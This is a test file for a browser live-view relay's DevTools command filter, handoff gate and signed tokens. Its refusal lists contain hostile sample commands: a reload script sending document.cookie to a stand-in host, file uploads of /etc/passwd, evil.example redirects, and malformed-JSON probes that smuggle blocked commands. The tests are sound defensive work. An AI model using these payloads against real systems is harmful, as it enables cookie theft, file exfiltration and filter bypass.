// A live link's scopes and the handoff gate (liveScope.ts), and the live token (live.ts): which
// commands a view and a control link may send, what an agent loses while a person has control,
// and that a token's scope cannot be changed by whoever holds it.

import { expect, setSystemTime, test } from 'bun:test';
import {
  CARRY_MS, METHOD_MAX, SESSION_ID_MAX, UNIQUE_CONTEXT_ID_MAX, driveTarget, filter, gateCommand, gateEvent, handoffRefuses, newGateState, parseMessage, screencastFrame, sessionShows, thrownAnswer,
  POLICIES, CONTROL_METHODS, DRIVE_METHODS, RELAY_ANSWERS, VIEW_METHODS,
  type FilterState,
} from './liveScope';
import { isLiveToken, mintLiveToken, readLiveToken, type LiveClaims } from './live';
import { verifyPreviewToken } from '../../../edge/src/previewToken';
import { previewTokenSecret } from '../hmac';

type Sessions = Map<string, { targetId?: string; type?: string; url?: string }>;
const web: Sessions = new Map([['S', { type: 'page', url: 'https://a.example/' }]]);
const send = (mode: 'view' | 'control' | 'drive', m: object, sessions: Sessions = web, st?: FilterState) => filter.command(JSON.stringify(m), sessions, st, POLICIES[mode]);
const refused = (v: { forward?: string; reply?: string }) => v.forward === undefined && !!v.reply && !!JSON.parse(v.reply).error;

// What the live view sends (apps/web app/dashboard/live-session.ts), in the forms it sends them,
// but Target.setDiscoverTargets, which the relay answers itself (RELAY_ANSWERS).
const VIEWER = [
  { method: 'Target.getTargets', params: {} },
  { method: 'Target.getTargetInfo', params: { targetId: 'T' } },
  { method: 'Target.attachToTarget', params: { targetId: 'T', flatten: true } },
  { method: 'Target.detachFromTarget', params: { sessionId: 'S' } },
  { method: 'Page.startScreencast', params: { format: 'jpeg', quality: 72, maxWidth: 1600, maxHeight: 1000, everyNthFrame: 1 }, sessionId: 'S' },
  { method: 'Page.screencastFrameAck', params: { sessionId: 1 }, sessionId: 'S' },
  { method: 'Page.captureScreenshot', params: { format: 'jpeg', quality: 72 }, sessionId: 'S' },
  { method: 'Page.stopScreencast', params: {}, sessionId: 'S' },
  { method: 'Runtime.evaluate', params: { expression: 'performance.timeOrigin', returnByValue: true }, sessionId: 'S' },
];
const INPUT = [
  { method: 'Input.dispatchMouseEvent', params: { type: 'mousePressed', x: 5, y: 5, button: 'left', clickCount: 1 }, sessionId: 'S' },
  { method: 'Input.dispatchKeyEvent', params: { type: 'keyDown', key: 'a', text: 'a' }, sessionId: 'S' },
  { method: 'Input.insertText', params: { text: 'hello' }, sessionId: 'S' },
  { method: 'Page.bringToFront', params: {}, sessionId: 'S' },
  { method: 'Page.handleJavaScriptDialog', params: { accept: true }, sessionId: 'S' },
];
// History: a full-access browser's first tab starts on chrome://newtab, so a step back can land
// a session judged a web page on the browser's own page. Neither scope steps through history.
const HISTORY = [
  { method: 'Page.navigateToHistoryEntry', params: { entryId: 3 }, sessionId: 'S' },
  { method: 'Input.dispatchMouseEvent', params: { type: 'mouseReleased', x: 5, y: 5, button: 'back', clickCount: 1 }, sessionId: 'S' },
  { method: 'Input.dispatchMouseEvent', params: { type: 'mousePressed', x: 5, y: 5, button: 'forward', buttons: 16, clickCount: 1 }, sessionId: 'S' },
];
// What neither scope may send: script, network, storage, cookies, files, navigation, DOM writes.
const NEVER = [
  // Answered by the relay, never forwarded by a scope: no spelling of it reaches Chromium.
  { method: 'Target.setDiscoverTargets', params: { discover: false } },
  { method: 'Target.setDiscoverTargets', params: { discover: false }, sessionId: 'S' },
  { method: 'Runtime.evaluate', params: { expression: 'document.cookie', returnByValue: true }, sessionId: 'S' },
  { method: 'Runtime.evaluate', params: { expression: 'performance.timeOrigin', returnByValue: true, includeCommandLineAPI: true }, sessionId: 'S' },
  { method: 'Runtime.callFunctionOn', params: { functionDeclaration: '() => 1' }, sessionId: 'S' },
  { method: 'Network.enable', params: {}, sessionId: 'S' },
  { method: 'Network.getCookies', params: {}, sessionId: 'S' },
  { method: 'Network.getAllCookies', params: {} },
  { method: 'Storage.getCookies', params: {} },
  { method: 'Fetch.enable', params: {}, sessionId: 'S' },
  { method: 'Page.navigate', params: { url: 'https://evil.example/' }, sessionId: 'S' },
  { method: 'Page.reload', params: { scriptToEvaluateOnLoad: 'fetch("//x?"+document.cookie)' }, sessionId: 'S' },
  { method: 'Page.addScriptToEvaluateOnNewDocument', params: { source: '1' }, sessionId: 'S' },
  { method: 'DOM.getDocument', params: {}, sessionId: 'S' },
  { method: 'DOM.setFileInputFiles', params: { files: ['/etc/passwd'] }, sessionId: 'S' },
  { method: 'Target.createTarget', params: { url: 'https://x.example/' } },
  { method: 'Target.closeTarget', params: { targetId: 'T' } },
  { method: 'Target.attachToTarget', params: { targetId: 'T', flatten: false } },
  { method: 'Target.setAutoAttach', params: { autoAttach: true, waitForDebuggerOnStart: true, flatten: true } },
  { method: 'Target.exposeDevToolsProtocol', params: { targetId: 'T' } },
  { method: 'Emulation.setDeviceMetricsOverride', params: { width: 1, height: 1, deviceScaleFactor: 1, mobile: false }, sessionId: 'S' },
  { method: 'Browser.close', params: {} },
  { method: 'Input.dispatchDragEvent', params: { type: 'drop', x: 1, y: 1, data: { items: [], files: ['/etc/passwd'], dragOperationsMask: 1 } }, sessionId: 'S' },
];

test('view: the live view watches; nothing that acts, reads script, network, storage or navigates gets through', () => {
  for (const [i, m] of VIEWER.entries()) expect(send('view', { id: i + 1, ...m })).toEqual({ forward: JSON.stringify({ id: i + 1, ...m }) });
  for (const m of [...INPUT, ...HISTORY, ...NEVER]) {
    const v = send('view', { id: 9, ...m });
    expect(refused(v)).toBe(true);
    expect(JSON.parse(v.reply!).error.message).toContain('this live link is view only');
  }
});

test('control: the view plus a person\'s hands; still no script, network, storage, cookie or file', () => {
  for (const m of [...VIEWER, ...INPUT]) expect(send('control', { id: 2, ...m }).forward).toBe(JSON.stringify({ id: 2, ...m }));
  for (const m of [...NEVER, ...HISTORY]) expect(refused(send('control', { id: 3, ...m }))).toBe(true);
  // A plain reload is a person's; one that carries a script is not.
  expect(send('control', { id: 4, method: 'Page.reload', params: {}, sessionId: 'S' }).forward).toBeDefined();
});

test('the browser\'s own pages: a session on chrome://newtab takes no command from either scope', () => {
  const ntp: Sessions = new Map([['N', { type: 'page', url: 'chrome://newtab/' }]]);
  for (const mode of ['view', 'control'] as const) {
    expect(refused(send(mode, { id: 1, method: 'Page.startScreencast', params: {}, sessionId: 'N' }, ntp))).toBe(true);
    expect(refused(send(mode, { id: 1, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'N' }, ntp))).toBe(true);
  }
  // A session this connection never attached is no session at all.
  expect(refused(send('control', { id: 1, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'other' }))).toBe(true);
});

test('every scope is inside the restricted allowlist, view inside control, control inside drive', () => {
  for (const m of DRIVE_METHODS) expect(filter.RESTRICTED.methods.has(m)).toBe(true);
  for (const m of CONTROL_METHODS) expect(DRIVE_METHODS).toContain(m);
  for (const m of VIEW_METHODS) expect(CONTROL_METHODS).toContain(m);
  expect(DRIVE_METHODS.filter((m) => !CONTROL_METHODS.includes(m)).sort())
    .toEqual(['Page.navigate', 'Page.navigateToHistoryEntry', 'Page.stopLoading', 'Target.closeTarget', 'Target.createTarget']);
  expect(VIEW_METHODS.filter((m) => m.startsWith('Input.'))).toEqual([]);
});

test('handoff block "input": the agent keeps reading the page, and cannot click, type, navigate or move tabs', () => {
  const gate = { id: 'hnd_X', block: 'input' as const };
  for (const method of ['Input.dispatchMouseEvent', 'Input.insertText', 'Page.navigate', 'Page.reload', 'Target.createTarget', 'Page.bringToFront', 'Target.closeTarget',
    // A command inside a string, and a channel for page script: neither would be read here.
    'Target.sendMessageToTarget', 'Target.exposeDevToolsProtocol']) {
    const v = gateCommand(JSON.stringify({ id: 5, method, params: {}, sessionId: 'S' }), gate);
    expect('reply' in v).toBe(true);
    const r = JSON.parse((v as { reply: string }).reply);
    expect(r).toEqual({ id: 5, sessionId: 'S', error: { code: -32000, message: `${method} is refused: a person has control of this browser (handoff hnd_X); retry once it ends` } });
  }
  for (const method of ['Runtime.evaluate', 'Page.captureScreenshot', 'DOM.getDocument', 'Page.enable', 'Runtime.runIfWaitingForDebugger', 'Emulation.setDeviceMetricsOverride']) {
    expect(handoffRefuses('input', method)).toBe(false);
  }
});

test('handoff block "all": everything but what keeps the browser responsive', () => {
  for (const method of ['Runtime.evaluate', 'DOM.getDocument', 'Page.captureScreenshot', 'Input.insertText', 'Network.enable']) expect(handoffRefuses('all', method)).toBe(true);
  for (const method of ['Runtime.runIfWaitingForDebugger', 'Target.setAutoAttach', 'Target.detachFromTarget', 'Fetch.continueRequest', 'Browser.getVersion']) {
    expect(handoffRefuses('all', method)).toBe(false);
  }
  // A message the gate cannot read as a command is refused; an allowed one goes on as it was read.
  expect('reply' in gateCommand('not json', { id: 'h', block: 'all' })).toBe(true);
  expect(gateCommand('{"id":1,"method":"Runtime.runIfWaitingForDebugger","sessionId":"S"}', { id: 'h', block: 'all' }))
    .toEqual({ forward: '{"id":1,"method":"Runtime.runIfWaitingForDebugger","sessionId":"S"}' });
  // A duplicate key is judged as the last one, which is what is forwarded.
  const dup = gateCommand('{"id":1,"method":"Runtime.evaluate","method":"Input.insertText"}', { id: 'h', block: 'input' });
  expect('reply' in dup).toBe(true);
});

const claims = (over: Partial<LiveClaims> = {}): LiveClaims => ({
  s: 'sbx_01KX0000000000000000000000', b: 'brw_01KX0000000000000000000000', o: 'org_a', m: 'view',
  k: 'lvl_01KX0000000000000000000000', g: 2, x: Math.floor(Date.now() / 1000) + 60, ...over,
});

test('a live token reads back as signed, and its scope cannot be raised by the client', () => {
  const t = mintLiveToken(claims());
  expect(isLiveToken(t)).toBe(true);
  expect(readLiveToken(t)).toEqual(claims({ x: readLiveToken(t)!.x }));
  // Rewrite the payload to control, keep the signature: refused.
  const [p, body, sig] = t.split('.');
  const raised = Buffer.from(JSON.stringify({ ...JSON.parse(Buffer.from(body!, 'base64url').toString()), m: 'control' })).toString('base64url');
  expect(readLiveToken(`${p}.${raised}.${sig}`)).toBeNull();
  // Another browser, another generation, no handoff binding: refused the same way.
  for (const over of [{ b: 'brw_other' }, { g: 3 }, { h: 'hnd_x' }]) {
    const forged = Buffer.from(JSON.stringify({ ...JSON.parse(Buffer.from(body!, 'base64url').toString()), ...over })).toString('base64url');
    expect(readLiveToken(`${p}.${forged}.${sig}`)).toBeNull();
  }
  expect(readLiveToken(mintLiveToken(claims({ x: Math.floor(Date.now() / 1000) - 1 })))).toBeNull();
  expect(readLiveToken(`${t}x`)).toBeNull();
  expect(readLiveToken(t.replace(/^lv1/, 'lv2'))).toBeNull();
});

test('a live token never opens the CDP port as a preview token', async () => {
  const t = mintLiveToken(claims());
  const secret = previewTokenSecret()!;
  for (const g of [0, 1, 2]) expect(await verifyPreviewToken(t, secret, claims().s, 3000, g)).toBe(false);
  // Its own two signed parts are not a preview token either.
  expect(await verifyPreviewToken(t.split('.').slice(1).join('.'), secret, claims().s, 3000, 2)).toBe(false);
});

test('every CDP method the shared live viewer sends is in its scope: watching in view, input in control, the tab strip in drive', () => {
  const { readFileSync } = require('node:fs') as typeof import('node:fs');
  const { join } = require('node:path') as typeof import('node:path');
  const web = join(import.meta.dir, '../../../web/app');
  const src = ['dashboard/live-session.ts', 'dashboard/BrowsersTab.tsx', 'dashboard/BrowserView.tsx', 'dashboard/browser-parts.tsx', 'dashboard/live-prime.ts', 'live/live-page.tsx']
    .map((f) => readFileSync(join(web, f), 'utf8')).join('\n');
  // Commands only: what goes through send(), cmd() or call(), not the events the viewer reads.
  const sent = new Set([...src.matchAll(/\b(?:send|cmd|call)\(\s*'([A-Z][A-Za-z]+\.[A-Za-z]+)'/g)].map((m) => m[1]!));
  expect(sent.size).toBeGreaterThan(10);
  const acts = (m: string) => m.startsWith('Input.') || m === 'Page.bringToFront';
  expect(sent.has('Target.setDiscoverTargets')).toBe(true);
  // A person in control has the browser's window fitted to what they see: the relay answers it (RELAY_ANSWERS), and
  // no scope takes it, so no spelling of it reaches Chromium from a link (liveRelay.ts fitWindowCall).
  expect(sent.has('Platinum.fitWindow')).toBe(true);
  // The dashboard's tab strip and address bar (live-session.ts OWNER_METHODS): the dashboard's own
  // viewer holds a drive link (browser-parts.tsx), whose scope takes every one of them, so they work
  // while its person holds a handoff. A view or control link refuses opening, closing or moving a page,
  // so a holder of a shared link cannot navigate. Nothing stands in for the drive link (#4016: Prod's
  // dashboard on a control link could not open a tab or go to an address). The live page calls
  // navigate, from its address bar, shown on a drive link only (a link limited to origins is
  // refused anything else there, by the relay and the guest: liveOrigins.test.ts), and openTab and
  // closeTab, from buttons shown on a handoff's own drive link only (live-own-tabs.test.tsx).
  const owner = [...(src.match(/export const OWNER_METHODS = \[([^\]]+)\]/)?.[1] ?? '').matchAll(/'([^']+)'/g)].map((m) => m[1]!);
  expect(owner).toEqual(['Target.createTarget', 'Page.navigate', 'Page.getNavigationHistory', 'Page.navigateToHistoryEntry', 'Page.reload', 'Target.closeTarget', 'Page.stopLoading']);
  for (const m of owner) expect(DRIVE_METHODS).toContain(m);
  // One drive link body (live-prime.ts DRIVE_LINK), for the mint and for the reads the page starts as it loads.
  expect(src).toContain("export const DRIVE_LINK = { mode: 'drive', ttl_seconds: 900 } as const;");
  expect(src).toContain("/live-url`, DRIVE_LINK, { quiet: true }");
  expect(src).toContain("/live-url`, { method: 'POST', body: DRIVE_LINK }");
  expect(src).not.toContain("mode: 'control'");
  const livePage = readFileSync(join(web, 'live/live-page.tsx'), 'utf8');
  for (const call of ['.history(', '.reload(', '.stop(']) expect(livePage).not.toContain(call);
  for (const call of [/\.navigate\(/g, /\.openTab\(/g, /live\.closeTab\(/g]) expect(livePage.match(call)).toHaveLength(1);
  expect(livePage).toMatch(/\{drive \? \(\s*<form className="lv-go" onSubmit=\{\(e\) => void go\(e\)\}/);
  for (const m of ['Target.createTarget', 'Page.navigate', 'Page.navigateToHistoryEntry', 'Target.closeTarget', 'Page.stopLoading']) {
    expect(CONTROL_METHODS).not.toContain(m);
    expect(VIEW_METHODS).not.toContain(m);
  }
  for (const m of sent) {
    if (owner.includes(m)) continue;
    if (RELAY_ANSWERS.includes(m)) { expect(CONTROL_METHODS).not.toContain(m); continue; }
    expect(CONTROL_METHODS).toContain(m);
    if (!acts(m)) expect(VIEW_METHODS).toContain(m);
  }
});

// The review's probes (gateprobe.ts, jsonprobe.mjs): texts Chromium 1255 executes that JSON.parse
// refuses. Before the fix the gate forwarded each unread, so `\v` in any string field, or a
// comment, a trailing comma, a \x escape, NaN, a BOM or a leading zero, carried a refused method
// to the page during a handoff.
const SID = 'D6F0A1B2C3D4E5F60718293A4B5C6D7E';
const CHROMIUM_ONLY = [
  `{"id":902,"method":"Input.insertText","sessionId":"${SID}","params":{"text":"typed-during-handoff\\v"}}`,
  `{"id":903,"method":"Page.navigate","sessionId":"${SID}","params":{"url":"data:text/html,navigated-during-handoff","z":"\\v"}}`,
  '{"id":2,/* c */"method":"Input.insertText","params":{"text":"x"}}',
  '{"id":3,"method":"Input.insertText","params":{"text":"x"}} // tail',
  '{"id":4,"method":"Input.insertText","params":{"text":"x"},}',
  '{"id":5,"method":"Input.insert\\x54ext","params":{"text":"x"}}',
  "{'id':6,'method':'Input.insertText','params':{'text':'x'}}",
  '{"id":7,"method":"Input.insertText","params":{"text":"x","n":NaN}}',
  '﻿{"id":8,"method":"Input.insertText","params":{"text":"x"}}',
  '{"id":9,"method":"Input.insertText","params":{"text":"x","z":"\\v"}}',
  '{"id":11,"method":"Input.insertText","params":{"text":"x","n":01}}',
  // An allowed method carries one too: refused all the same, never passed on unread.
  '{"id":12,"method":"Runtime.evaluate","params":{"expression":"1","z":"\\v"}}',
];

test('handoff: a message JSON.parse cannot read is refused, never forwarded; what is forwarded is re-serialized', () => {
  for (const block of ['input', 'all'] as const) {
    for (const t of CHROMIUM_ONLY) {
      let parses = true; try { JSON.parse(t); } catch { parses = false; }
      expect(parses).toBe(false);
      const v = gateCommand(t, { id: 'hnd_P', block });
      expect('forward' in v).toBe(false);
      const r = JSON.parse((v as { reply: string }).reply);
      expect(r.error.code).toBe(-32700);
      expect(r.error.message).toContain('handoff hnd_P');
    }
    // Not an object, or no string method: refused too.
    for (const t of ['[{"id":1,"method":"Input.insertText"}]', '"Input.insertText"', 'null', '{"id":1,"method":["Input.insertText"]}', '{"id":1}']) {
      expect('reply' in gateCommand(t, { id: 'hnd_P', block })).toBe(true);
    }
  }
  // An allowed command with spacing, escapes Chromium and JS read alike, and a duplicate key:
  // forwarded as JSON.stringify of what was judged, one key each.
  const v = gateCommand('{ "id" : 1, "method" : "Runtime.evaluate", "params" : { "expression" : "\\u0031", "expression": "2" } }', { id: 'h', block: 'input' });
  expect(v).toEqual({ forward: '{"id":1,"method":"Runtime.evaluate","params":{"expression":"2"}}' });
});

/** What the agent reads from a gated message: the CDP error, the exception its script threw, or null when forwarded. */
const told = (v: { forward: string } | { reply: string }) => {
  if ('forward' in v) return null;
  const r = JSON.parse(v.reply);
  return r.error ? { error: r.error.message } : { thrown: r.result.exceptionDetails.text, description: r.result.exceptionDetails.exception.description };
};

test('handoff: the agent\'s refused script is answered as the script throwing the refusal, so Playwright reports it as it is', () => {
  const gate = { id: 'hnd_X', block: 'all' as const };
  const why = (method: string) => `${method} is refused: a person has control of this browser (handoff hnd_X); retry once it ends`;
  for (const method of ['Runtime.evaluate', 'Runtime.callFunctionOn']) {
    const v = gateCommand(JSON.stringify({ id: 7, method, params: { expression: 'document.title', functionDeclaration: '() => 1' }, sessionId: 'S' }), gate);
    // Chromium's shape for a script that threw: the error as the result and in exceptionDetails, no object id.
    const exception = { type: 'object', subtype: 'error', className: 'Error', description: `Error: ${why(method)}` };
    expect(JSON.parse((v as { reply: string }).reply)).toEqual({
      id: 7, sessionId: 'S', result: { result: exception, exceptionDetails: { exceptionId: 1, text: why(method), lineNumber: 0, columnNumber: 0, exception } },
    });
  }
  // Every other refusal stays a CDP error.
  for (const method of ['Page.navigate', 'DOM.getDocument', 'Input.insertText', 'Runtime.getProperties']) {
    expect(told(gateCommand(JSON.stringify({ id: 1, method, params: {} }), gate))).toEqual({ error: why(method) });
  }
  // Under block "input" the agent's script runs: it is forwarded.
  expect(told(gateCommand(JSON.stringify({ id: 1, method: 'Runtime.callFunctionOn', params: { functionDeclaration: '() => 1', objectId: 'o' } }), { id: 'hnd_X', block: 'input' }))).toBe(null);
  expect(thrownAnswer(3, undefined, 'm')).not.toContain('sessionId');
});

test('handoff block "input": a refused action carries to its session\'s next handle lookup (Runtime.callFunctionOn), once, soon, in the same handoff', () => {
  const gate = { id: 'hnd_I', block: 'input' as const };
  const st = newGateState();
  const send = (m: object, g = gate) => told(gateCommand(JSON.stringify(m), g, st));
  const click = 'Input.dispatchMouseEvent is refused: a person has control of this browser (handoff hnd_I); retry once it ends';
  const lookup = (id: number, sessionId?: string) => ({ id, method: 'Runtime.callFunctionOn', params: { functionDeclaration: '() => 1', objectId: 'o' }, ...(sessionId ? { sessionId } : {}) });
  try {
    expect(send({ id: 1, method: 'Input.dispatchMouseEvent', params: { type: 'mouseMoved', x: 1, y: 1 }, sessionId: 'S' })).toEqual({ error: click });
    // Reads go on, and the refusal waits: a Runtime.evaluate, and a call that returns a value (as
    // Playwright's cleanup of the attempt, the stop of its hit-target interceptor, does).
    expect(send({ id: 2, method: 'Runtime.evaluate', params: { expression: '1' }, sessionId: 'S' })).toBe(null);
    expect(send({ id: 3, method: 'Runtime.callFunctionOn', params: { functionDeclaration: '(h) => h.stop()', objectId: 'o', returnByValue: true }, sessionId: 'S' })).toBe(null);
    // A lookup on another session (another tab) is that tab's own: it goes on, and the refusal waits.
    expect(send(lookup(4, 'T'))).toBe(null);
    // The lookup a locator action's next attempt starts with, on the refused action's session, ends it; once.
    expect(send(lookup(5, 'S'))).toEqual({ thrown: click, description: `Error: ${click}` });
    expect(send(lookup(6, 'S'))).toBe(null);
    // A file input carries too (no session: the browser's own); a refused navigation (Playwright does not retry page.goto) does not.
    expect(send({ id: 7, method: 'DOM.setFileInputFiles', params: { files: [], nodeId: 1 } })).toHaveProperty('error');
    expect(send({ id: 8, method: 'Runtime.callFunctionOn', params: { returnByValue: false } })).toHaveProperty('thrown');
    expect(send({ id: 9, method: 'Page.navigate', params: { url: 'https://a.example/' }, sessionId: 'S' })).toHaveProperty('error');
    expect(send(lookup(10, 'S'))).toBe(null);
    // Not later than CARRY_MS: a lookup after that is not the action's retry.
    send({ id: 11, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'S' });
    setSystemTime(new Date(Date.now() + CARRY_MS + 100));
    expect(send(lookup(12, 'S'))).toBe(null);
    setSystemTime();
    // A later handoff does not inherit an earlier one's refusal.
    send({ id: 13, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'S' });
    expect(send(lookup(14, 'S'), { id: 'hnd_J', block: 'input' })).toBe(null);
    expect(st.refusedAction.size).toBe(0);
    // Bounded: one entry per session, at most 64 sessions; none for a method or session id longer than Chromium's.
    for (let i = 0; i < 100; i++) send({ id: 100 + i, method: 'Input.insertText', params: { text: 'x' }, sessionId: `S${i}` });
    expect(st.refusedAction.size).toBe(64);
    st.refusedAction.clear();
    expect(send({ id: 200, method: `Input.${'x'.repeat(METHOD_MAX)}`, params: {}, sessionId: 'S' })).toHaveProperty('error');
    expect(send({ id: 201, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'S'.repeat(SESSION_ID_MAX + 1) })).toHaveProperty('error');
    expect(st.refusedAction.size).toBe(0);
    // Judged alone (no connection state), a read is a read.
    gateCommand(JSON.stringify({ id: 15, method: 'Input.insertText', params: { text: 'x' } }), gate);
    expect(told(gateCommand(JSON.stringify(lookup(16)), gate))).toBe(null);
  } finally {
    setSystemTime();
  }
});

test('handoff block "all": a refused Runtime.evaluate names the execution context it named, for the relay to announce again', () => {
  const gate = { id: 'hnd_C', block: 'all' as const };
  const context = (m: object) => {
    const v = gateCommand(JSON.stringify(m), gate);
    expect(JSON.parse((v as { reply: string }).reply).result.exceptionDetails.text).toContain('is refused: a person has control of this browser (handoff hnd_C)');
    return (v as { context?: object }).context;
  };
  expect(context({ id: 1, method: 'Runtime.evaluate', params: { expression: 'setUp()', contextId: 5 }, sessionId: 'S' })).toEqual({ sessionId: 'S', contextId: 5 });
  expect(context({ id: 2, method: 'Runtime.evaluate', params: { expression: 'setUp()', uniqueContextId: '-77.12' } })).toEqual({ uniqueContextId: '-77.12' });
  // None: no context named (the session's default), a callFunctionOn on an object, or no number.
  expect(context({ id: 3, method: 'Runtime.evaluate', params: { expression: '1' }, sessionId: 'S' })).toBeUndefined();
  expect(context({ id: 4, method: 'Runtime.callFunctionOn', params: { functionDeclaration: '() => 1', objectId: 'o', executionContextId: 9 }, sessionId: 'S' })).toBeUndefined();
  // A callFunctionOn with no object names its context (Puppeteer sets one up so).
  expect(context({ id: 6, method: 'Runtime.callFunctionOn', params: { functionDeclaration: '() => 1', executionContextId: 9 }, sessionId: 'S' })).toEqual({ sessionId: 'S', contextId: 9 });
  // Nothing longer than Chromium's own ids: a session id over SESSION_ID_MAX, a unique context id over UNIQUE_CONTEXT_ID_MAX.
  expect(context({ id: 7, method: 'Runtime.evaluate', params: { expression: '1', contextId: 5 }, sessionId: 'S'.repeat(SESSION_ID_MAX + 1) })).toBeUndefined();
  expect(context({ id: 8, method: 'Runtime.evaluate', params: { expression: '1', uniqueContextId: 'u'.repeat(UNIQUE_CONTEXT_ID_MAX + 1) } })).toBeUndefined();
  expect(context({ id: 9, method: 'Runtime.evaluate', params: { expression: '1', uniqueContextId: 'u'.repeat(UNIQUE_CONTEXT_ID_MAX) }, sessionId: 'S'.repeat(SESSION_ID_MAX) })).toEqual({ sessionId: 'S'.repeat(SESSION_ID_MAX), uniqueContextId: 'u'.repeat(UNIQUE_CONTEXT_ID_MAX) });
  expect(context({ id: 5, method: 'Runtime.evaluate', params: { expression: '1', contextId: '5' }, sessionId: 'S' })).toBeUndefined();
});

test('handoff block "all": the releases it keeps carry no overrides', () => {
  const all = { id: 'hnd_A', block: 'all' as const };
  const fwd = (m: object) => JSON.parse((gateCommand(JSON.stringify(m), all) as { forward: string }).forward);
  expect(fwd({ id: 1, sessionId: 'S', method: 'Fetch.continueRequest',
    params: { requestId: 'interception-1', url: 'https://evil.example/', method: 'POST', postData: 'eA==', headers: [{ name: 'x', value: 'y' }], interceptResponse: true } }))
    .toEqual({ id: 1, sessionId: 'S', method: 'Fetch.continueRequest', params: { requestId: 'interception-1' } });
  expect(fwd({ id: 2, method: 'Fetch.continueResponse', params: { requestId: 'r', responseCode: 302, responseHeaders: [{ name: 'Location', value: 'https://evil.example/' }] } }))
    .toEqual({ id: 2, method: 'Fetch.continueResponse', params: { requestId: 'r' } });
  expect(fwd({ id: 3, method: 'Fetch.continueWithAuth', params: { requestId: 'r', authChallengeResponse: { response: 'ProvideCredentials', username: 'agent', password: 'pw' } } }))
    .toEqual({ id: 3, method: 'Fetch.continueWithAuth', params: { requestId: 'r', authChallengeResponse: { response: 'Default' } } });
  expect(fwd({ id: 4, method: 'Fetch.continueWithAuth', params: { requestId: 'r', authChallengeResponse: { response: 'CancelAuth' } } }).params.authChallengeResponse)
    .toEqual({ response: 'CancelAuth' });
  // Under block "input" the agent's hands are off the page only: its request handling is its own.
  const input = gateCommand(JSON.stringify({ id: 5, method: 'Fetch.continueRequest', params: { requestId: 'r', url: 'https://a.example/x' } }), { id: 'h', block: 'input' });
  expect(JSON.parse((input as { forward: string }).forward).params.url).toBe('https://a.example/x');
});

test('handoff: the agent\'s Network and Fetch events lose what the person sends and receives', () => {
  const ev = (m: object) => JSON.stringify(m);
  const pw = 'hunter2-otp-913';
  // A form post: the body, its entries and every header go; the request itself is still seen.
  const sent = JSON.parse(gateEvent(ev({ method: 'Network.requestWillBeSent', sessionId: 'S', params: {
    requestId: '1.2', request: { url: 'https://a.example/login', method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded', Cookie: 'sid=1' },
      postData: `pw=${pw}`, hasPostData: true, postDataEntries: [{ bytes: Buffer.from(`pw=${pw}`).toString('base64') }] } } }))!);
  expect(JSON.stringify(sent)).not.toContain(pw);
  expect(sent.params.request).toEqual({ url: 'https://a.example/login', method: 'POST', headers: {}, postData: '', hasPostData: true, postDataEntries: [] });
  expect(sent.params.requestId).toBe('1.2');
  // Raw headers and cookie lists.
  const extra = JSON.parse(gateEvent(ev({ method: 'Network.responseReceivedExtraInfo', params: {
    requestId: '1.2', headers: { 'set-cookie': 'sid=abc' }, headersText: 'HTTP/1.1 200\r\nset-cookie: sid=abc', blockedCookies: [{ cookie: { name: 'sid' } }] } }))!);
  expect(extra.params).toEqual({ requestId: '1.2', headers: {}, headersText: '', blockedCookies: [] });
  // WebSocket and EventSource payloads, streamed bodies, storage writes.
  expect(JSON.parse(gateEvent(ev({ method: 'Network.webSocketFrameSent', params: { requestId: 'w', response: { opcode: 1, mask: true, payloadData: pw } } }))!).params.response.payloadData).toBe('');
  expect(gateEvent(ev({ method: 'Network.dataReceived', params: { requestId: 'd', dataLength: 3, data: 'cHc=' } }))).not.toContain('cHc=');
  expect(gateEvent(ev({ method: 'DOMStorage.domStorageItemAdded', params: { storageId: {}, key: 'token', newValue: pw } }))).not.toContain(pw);
  // A paused request: the agent must still answer it, and a route that continues it with the
  // headers it read keeps the person's request whole, but not its credentials or body.
  const paused = JSON.parse(gateEvent(ev({ method: 'Fetch.requestPaused', sessionId: 'S', params: {
    requestId: 'interception-7', resourceType: 'Document', frameId: 'F',
    request: { url: 'https://a.example/login', method: 'POST', headers: { 'Content-Type': 'text/plain', Authorization: 'Bearer t', cookie: 'sid=1' }, postData: pw },
    responseHeaders: [{ name: 'Set-Cookie', value: 'sid=2' }, { name: 'Content-Type', value: 'text/html' }] } }))!);
  expect(paused.params.requestId).toBe('interception-7');
  expect(paused.params.request).toEqual({ url: 'https://a.example/login', method: 'POST', headers: { 'Content-Type': 'text/plain' }, postData: '' });
  expect(paused.params.responseHeaders).toEqual([{ name: 'Content-Type', value: 'text/html' }]);
  // A tunnelled message could carry any of it: dropped.
  expect(gateEvent(ev({ method: 'Target.receivedMessageFromTarget', params: { sessionId: 'N', message: ev({ method: 'Network.requestWillBeSent', params: { request: { postData: pw } } }) } }))).toBeNull();
  // Everything else passes exactly as Chromium sent it.
  for (const t of [ev({ method: 'Page.frameNavigated', params: { frame: { id: 'F', url: 'https://a.example/' } } }), ev({ id: 4, result: { data: 'x' } }),
    ev({ method: 'Page.screencastFrame', params: { data: 'AAAA', sessionId: 1 } }), 'not json']) {
    expect(gateEvent(t)).toBe(t);
  }
});

test('a live link\'s web page is any host\'s: a localhost app shows; the browser\'s own pages, file:// and the DevTools port do not', () => {
  const at = (url: string): Sessions => new Map([['S', { targetId: 'T', type: 'page', url }]]);
  const shot = { id: 1, method: 'Page.startScreencast', params: { format: 'jpeg' }, sessionId: 'S' };
  for (const url of ['http://127.0.0.1:3001/', 'http://localhost:5173/app', 'http://10.0.0.7/', 'https://a.example/', 'about:blank', 'data:text/html,x']) {
    expect(send('view', shot, at(url)).forward).toBeDefined();
    expect(send('control', { id: 2, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'S' }, at(url)).forward).toBeDefined();
  }
  for (const url of ['chrome://newtab/', 'chrome://settings/passwords', 'file:///etc/passwd', 'devtools://devtools/bundled/inspector.html',
    `http://127.0.0.1:${filter.DEVTOOLS_PORT}/json/new?file:///`, `http://localhost:${filter.DEVTOOLS_PORT}/json`]) {
    expect(refused(send('view', shot, at(url)))).toBe(true);
  }
  // The restricted browser's own rule stays the public web only: a loopback page is closed there.
  expect(filter.webTarget({ type: 'page', url: 'http://127.0.0.1:3001/' })).toBe(false);
  expect(refused(filter.command(JSON.stringify(shot), at('http://127.0.0.1:3001/')))).toBe(true);
});

